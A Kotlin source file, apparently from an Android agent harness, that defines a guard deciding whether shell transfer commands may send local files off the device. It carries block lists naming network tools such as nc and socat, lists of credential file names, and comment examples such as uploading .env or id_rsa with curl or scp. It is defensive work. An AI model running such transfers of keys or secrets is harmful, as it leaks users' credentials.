package com.androidharness.app.tools

import java.io.File

/**
 * Which files may leave the device through a second transport (`scp`, `sftp`,
 * `ftp`, `curl`, `wget`, `rsync`), and whether the user has to agree first.
 *
 * The shell denylist cannot answer this: it sees command text, not the file a
 * command would read. `scp report.txt host:` and `scp keys/id_rsa host:` look the
 * same, and `curl -T .env https://x` reaches the network without naming a file
 * the denylist would recognize. This screen runs on the real arguments instead:
 * every readable operand is classified by name, extension and canonical path,
 * credentials are refused outright, and anything else sensitive needs an explicit
 * yes for that exact command. Ordinary API calls, Git and dependency downloads
 * carry no protected file, so they are untouched.
 *
 * Nothing here edits, redacts or removes a file. Refusing is the whole action.
 */
object TransferGuard {

    /** Credentials: never sent anywhere, whatever the user approves. */
    val SECRET_NAMES: Set<String> = setOf(
        "id_rsa", "id_dsa", "id_ecdsa", "id_ed25519", "id_ed448",
        ".netrc", ".pgpass", ".npmrc", ".pypirc", ".git-credentials", ".htpasswd",
        "keystore.properties", "local.properties", "secrets.properties",
    )

    /** Every private key and every signing store, by extension. */
    private val SECRET_EXTENSIONS = setOf(
        "jks", "keystore", "p12", "pfx", "pem", "key", "ppk", "gpg", "pgp", "kdbx", "kdb", "der", "asc",
    )

    /** Files sensitive enough that a send needs a yes for this exact command. */
    val CONSENT_NAMES: Set<String> = setOf(
        ".env", ".env.local", ".env.production", ".env.development", ".env.staging",
        ".env.test", "credentials", "credentials.json", "secrets.json", "secret.json",
        ".zsh_history", ".bash_history", ".python_history", ".node_repl_history",
    )

    /** Commands that can copy a readable file to another machine or to a service. */
    private val TRANSFER_COMMANDS = setOf(
        "scp", "sftp", "ftp", "curl", "wget", "rsync", "nc", "ncat", "netcat", "socat", "lftp",
        "tftp", "sshfs", "mosh", "aws", "gsutil", "rclone", "gcloud", "s3cmd", "azcopy", "gh",
    )

    /** Reason a transfer may not start. */
    sealed class Decision {
        abstract val message: String

        /** A credential file: refused, no approval path. */
        data class Denied(val path: String, val why: String) : Decision() {
            override val message =
                "Blocked: $path is $why. It is never sent out by a shell transfer. " +
                    "Nothing was uploaded and the file was not modified."
        }

        /** A file the user may still send, but only after saying yes for this command. */
        data class NeedsConsent(val paths: List<String>) : Decision() {
            override val message =
                "Approval required: this command sends ${paths.joinToString(", ")} off the device. " +
                    "Approve it only if you know what it contains."
        }
    }

    /** Argument values that name a file to read, by command. */
    private class Shape(
        /** Options whose next argument is the value (space separated), not a path. */
        val valueOptions: Set<String>,
        /** true when any non-option argument may be read from disk. */
        val allPositionalRead: Boolean,
        /** true when the final positional is a remote target, never a local read. */
        val lastIsDestination: Boolean,
    )

    private fun shape(name: String): Shape? = when (name) {
        "scp" -> Shape(setOf("-P", "-i", "-o", "-F", "-S", "-c", "-l", "-J", "-B", "-D", "-X"), true, true)
        "rsync" -> Shape(
            setOf("--rsh", "-e", "--rsync-path", "--filter", "--exclude", "--include", "--port", "--password-file", "--bwlimit", "--timeout"),
            true, true,
        )
        "sftp" -> Shape(setOf("-P", "-i", "-o", "-F", "-S", "-B", "-R", "-D", "-X", "-l"), true, false)
        "lftp" -> Shape(setOf("-u", "-p", "-e"), true, false)
        "ftp" -> Shape(emptySet(), true, false)
        "curl" -> Shape(
            setOf(
                "-o", "--output", "-H", "--header", "-d", "--data", "--data-raw", "--data-binary", "--data-urlencode",
                "-X", "--request", "-u", "--user", "-A", "--user-agent", "-e", "--referer", "--cacert", "--capath",
                "-w", "--write-out", "-m", "--max-time", "--retry", "--connect-timeout", "--resolve", "--cert",
                "--key", "--proxy", "-x", "--interface", "-b", "--cookie", "-c", "--cookie-jar", "--oauth2-bearer",
                "--url", "--form", "-F", "--header-file", "--unix-socket", "--limit-rate",
            ),
            false, false,
        )
        "wget" -> Shape(
            setOf("-O", "--output-document", "-o", "--output-file", "-a", "--append-output", "-U", "--user-agent",
                "-P", "--directory-prefix", "-e", "--execute", "--header", "--user", "--password", "--post-data",
                "--body-data", "--ca-certificate", "--certificate", "--private-key"),
            false, false,
        )
        "nc", "ncat", "netcat", "socat" -> Shape(setOf("-s", "-p", "-w", "-I", "-O", "-T", "-X", "-x"), false, false)
        "sshfs" -> Shape(setOf("-p", "-o", "-C", "-F", "-S"), true, true)
        "mosh" -> Shape(setOf("-p", "--ssh"), false, false)
        "rclone" -> Shape(setOf("--config", "--log-file"), true, false)
        "aws" -> Shape(setOf("--region", "--profile", "--endpoint-url", "--output", "--query"), true, true)
        "gsutil" -> Shape(setOf("-o", "-h", "-u"), true, true)
        "gcloud" -> Shape(setOf("--project", "--format", "--account"), true, false)
        "s3cmd" -> Shape(setOf("-c", "--config", "--ca-certs"), true, true)
        "azcopy" -> Shape(setOf("--log-location"), true, true)
        "gh" -> Shape(setOf("--repo", "-R", "--hostname", "--limit", "-L", "--body", "-b", "--title", "-t"), true, false)
        "tftp" -> Shape(setOf("-l"), true, false)
        else -> null
    }

    fun isTransferCommand(name: String): Boolean = name in TRANSFER_COMMANDS

    /**
     * Reads that a transfer command names. `curl -T file`, `-d @file`, `--data-binary @file`,
     * `-F name=@file` and the upload sub-commands of cloud CLIs all count.
     */
    fun localSources(tokens: List<String>): List<String> {
        if (tokens.isEmpty()) return emptyList()
        val name = tokens[0].substringAfterLast('/')
        val shape = shape(name) ?: return emptyList()
        val found = mutableListOf<String>()
        val positional = mutableListOf<String>()
        var index = 1
        var afterDoubleDash = false
        while (index < tokens.size) {
            val token = tokens[index]
            if (afterDoubleDash) { positional += token; index++; continue }
            if (token == "--") { afterDoubleDash = true; index++; continue }
            if (name == "curl" || name == "wget") {
                val read = uploadTarget(name, token, tokens.getOrNull(index + 1))
                if (read != null) { found += read.first; if (read.second) index++ }
            }
            when {
                token.startsWith("--") && '=' in token -> {
                    if (token.substringBefore('=') in shape.valueOptions) {
                        // --data=@file and --form a=@file still read a local file.
                        if (name == "curl" || name == "wget") {
                            token.substringAfter('=').takeIf { it.startsWith("@") || it.startsWith("- ") }
                                ?.let { it.removePrefix("@").removePrefix("- ").trim() }
                                ?.takeIf { it.isNotEmpty() && it != "-" }
                                ?.let { found += it }
                        }
                    }
                }
                // A word that already carries its value (`--post-file=x`) leaves the next
                // argument alone; otherwise it is that option's value.
                token in shape.valueOptions && index + 1 < tokens.size && !token.contains('=') -> { index++ }
                token.startsWith("-") && token.length > 1 -> Unit
                else -> positional += token
            }
            index++
        }
        if (shape.allPositionalRead && positional.isNotEmpty()) {
            val readable = if (shape.lastIsDestination) positional.dropLast(1) else positional
            for (candidate in readable) {
                if (candidate == "-" || looksRemote(candidate, name)) continue
                found += candidate
            }
        }
        return found.distinct()
    }

    /** `curl -T file`, `-d @file` and `wget --post-file file` read a local file. */
    private fun uploadTarget(name: String, token: String, next: String?): Pair<String, Boolean>? {
        fun clean(raw: String): String? {
            val path = raw.removePrefix("@").takeIf { it.isNotEmpty() && !it.startsWith("-") && it != "-" } ?: return null
            // A word that is clearly a URL is not a local file to read.
            return path.takeUnless { it.contains("://") || it.startsWith("data:") }
        }
        return when {
            name == "curl" && (token == "-T" || token == "--upload-file") ->
                next?.let(::clean)?.let { it to true }
            name == "curl" && (token.startsWith("-T") && token.length > 2) -> clean(token.substring(2))?.let { it to false }
            name == "curl" && token.startsWith("--upload-file=") ->
                clean(token.substringAfter('='))?.let { it to false }
            // `-d @file` and `-F name=@file` in their glued forms.
            name == "curl" && token.startsWith("--data") && '=' in token && token.substringAfter('=').startsWith("@") ->
                clean(token.substringAfter('='))?.let { it to false }
            name == "curl" && token.startsWith("-d") && token.length > 2 && token[2] == '@' ->
                clean(token.substring(2))?.let { it to false }
            name == "curl" && token.startsWith("-F") && token.length > 2 && token.substring(2).substringAfter('=', "").startsWith("@") ->
                clean(token.substring(2).substringAfter('='))?.let { it to false }
            name == "curl" && (token == "--data" || token == "--data-raw" || token == "--data-binary" || token == "--data-urlencode" || token == "-d") ->
                next?.takeIf { it.startsWith("@") }?.let(::clean)?.let { it to true }
            name == "curl" && (token == "-F" || token == "--form") ->
                next?.let { value ->
                    value.substringAfter('=', "").takeIf { it.startsWith("<") || it.startsWith("@") }
                        ?.let(::clean)
                }?.let { it to true }
            // The glued form carries the file in the same word, so nothing else sees it.
            name == "wget" && (token.startsWith("--post-file=") || token.startsWith("--body-file=")) ->
                clean(token.substringAfter('='))?.let { it to false }
            name == "wget" && (token == "--post-file" || token == "--body-file") ->
                next?.let { it to true }
            else -> null
        }
    }

    private fun looksRemote(value: String, name: String): Boolean {
        if (':'.let { value.contains("://") } || value.startsWith("http://") || value.startsWith("https://") ||
            value.startsWith("s3://") || value.startsWith("gs://") || value.startsWith("ftp://") ||
            value.startsWith("git@") || value.startsWith("ssh://")
        ) return true
        // user@host:path and host:path are destinations; a bare name is a local file.
        return Regex("""^[A-Za-z0-9._-]+@[A-Za-z0-9._-]+:.*""").matches(value) ||
            Regex("""^[A-Za-z0-9._-]+:[^/].*""").matches(value)
    }

    /** Classification of one source file. */
    fun classify(source: String, cwd: File? = null): Source {
        val file = File(source).let { if (it.isAbsolute) it else cwd?.let { base -> File(base, source) } ?: it }
        val canonical = runCatching { file.canonicalPath }.getOrElse { file.absolutePath }
        val name = file.name.lowercase()
        val extension = name.substringAfterLast('.', "")
        // .env files belong to the project: they hold its settings and its tokens, so a
        // send is the user's call. A private key or a signing store is never the user's
        // call through a shell command, and a credentials folder decides for its contents.
        val consent = name in CONSENT_NAMES || name.startsWith(".env") || name.endsWith(".env") ||
            extension == "env"
        if (consent) return Source(canonical, Kind.Consent)
        val why = when {
            name in SECRET_NAMES -> "a credential file"
            // id_rsa, id_ed25519, id_ecdsa and any other id_* key the ssh client makes.
            name.startsWith("id_") -> "a private key"
            extension in SECRET_EXTENSIONS -> "a private key or signing store"
            underSecretDir(canonical) -> "inside a credentials folder"
            else -> null
        }
        if (why != null) return Source(canonical, Kind.Secret)
        return Source(canonical, Kind.Ordinary)
    }

    enum class Kind { Ordinary, Consent, Secret }

    data class Source(val path: String, val kind: Kind)

    /** Every source [command] would read, or null when it is not a transfer command. */
    fun sources(command: String, cwd: File? = null): List<Source>? {
        val segments = command.split(';', '&', '|', '\n').map { it.trim() }.filter { it.isNotEmpty() }
        val sources = mutableListOf<Source>()
        var transfer = false
        for (segment in segments) {
            val tokens = tokenize(segment)
            if (tokens.isEmpty()) continue
            val first = tokens[0].substringAfterLast('/')
            if (!isTransferCommand(first)) continue
            transfer = true
            for (path in localSources(tokens)) sources += classify(path, cwd)
        }
        return if (transfer) sources.distinctBy { it.path } else null
    }

    /**
     * The decision for [command], or null when nothing protected leaves the device.
     * A secret anywhere in the command wins over consent for the rest.
     */
    fun decision(command: String, cwd: File? = null): Decision? {
        // `F=.env; scp $F host:` names the same file as `scp .env host:`.
        val sources = sources(expandVariables(command), cwd) ?: return null
        val secret = sources.firstOrNull { it.kind == Kind.Secret }
        if (secret != null) return Decision.Denied(secret.path, secretReason(secret.path))
        val consent = sources.filter { it.kind == Kind.Consent }
        return if (consent.isEmpty()) null else Decision.NeedsConsent(consent.map { it.path })
    }

    private fun secretReason(path: String): String {
        val name = path.substringAfterLast('/').lowercase()
        val extension = name.substringAfterLast('.', "")
        return when {
            name in SECRET_NAMES -> "a credential file"
            extension in SECRET_EXTENSIONS -> "a private key or signing store"
            else -> "inside a credentials folder"
        }
    }

    private fun underSecretDir(canonical: String): Boolean = AccessGuard.isSecretDirectory(canonical)

    /**
     * Applies the command's own `NAME=value` assignments to `$NAME` and `${NAME}`
     * so a path passed through a variable is judged as written.
     */
    fun expandVariables(command: String): String {
        val values = mutableMapOf<String, String>()
        val assignment = Regex("""(?:^|[\s;&|])([A-Za-z_][A-Za-z0-9_]*)=("[^"]*"|'[^']*'|[^\s;&|]+)""")
        assignment.findAll(command).forEach { match ->
            values[match.groupValues[1]] = match.groupValues[2].trim('"', '\'')
        }
        if (values.isEmpty()) return command
        var expanded = command
        for ((name, value) in values.entries.sortedByDescending { it.key.length }) {
            expanded = expanded.replace("${'$'}{$name}", value).replace("${'$'}$name", value)
        }
        return expanded
    }

    /** Shell words, honouring single and double quotes. Good enough to name operands. */
    private fun tokenize(segment: String): List<String> {
        val tokens = mutableListOf<String>()
        val current = StringBuilder()
        var quote: Char? = null
        var started = false
        for (ch in segment) {
            when {
                quote != null && ch == quote -> { quote = null; started = true }
                quote != null -> current.append(ch)
                ch == '\'' || ch == '"' -> { quote = ch; started = true }
                ch.isWhitespace() -> {
                    if (started || current.isNotEmpty()) { tokens += current.toString(); current.clear(); started = false }
                }
                else -> current.append(ch)
            }
        }
        if (started || current.isNotEmpty()) tokens += current.toString()
        return tokens.map { it.trim('`') }.filter { it.isNotEmpty() }
    }
}
